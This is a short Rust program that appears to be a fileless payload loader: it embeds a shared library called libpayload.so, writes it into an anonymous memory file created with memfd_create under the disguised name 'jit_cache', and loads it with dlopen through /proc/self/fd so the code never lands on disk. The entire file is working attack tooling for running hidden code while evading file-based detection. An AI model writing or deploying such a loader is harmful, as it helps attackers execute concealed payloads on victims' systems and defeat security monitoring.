use std::ffi::CString;
use std::fs::File;
use std::io::Write;
use std::os::unix::io::FromRawFd;
use libloading::{Library, Symbol};

const PAYLOAD_BYTES: &[u8] = include_bytes!("../libpayload.so");

fn main() -> anyhow::Result<()> {
    println!("[*] Memfd Loader Started");

    // 1. Create anonymous memory file (Syscall 319)
    let name = CString::new("jit_cache").unwrap(); 
    let fd = unsafe {
        libc::syscall(libc::SYS_memfd_create, name.as_ptr(), libc::MFD_CLOEXEC)
    };

    if fd < 0 {
        anyhow::bail!("memfd_create failed");
    }
    println!("[*] Created anonymous file (fd: {})", fd);

    // 2. Write Payload to the file descriptor
    {
        let mut file = unsafe { File::from_raw_fd(fd as i32) };
        file.write_all(PAYLOAD_BYTES)?;
        std::mem::forget(file); // Keep FD open
    }
    
    // 3. Load via /proc path using dlopen
    let path = format!("/proc/self/fd/{}", fd);
    println!("[*] Loading library from: {}", path);

    unsafe {
        let _lib = Library::new(&path)?;
        println!("[+] Library loaded successfully!");
    }

    println!("[*] Exiting.");
    Ok(())
}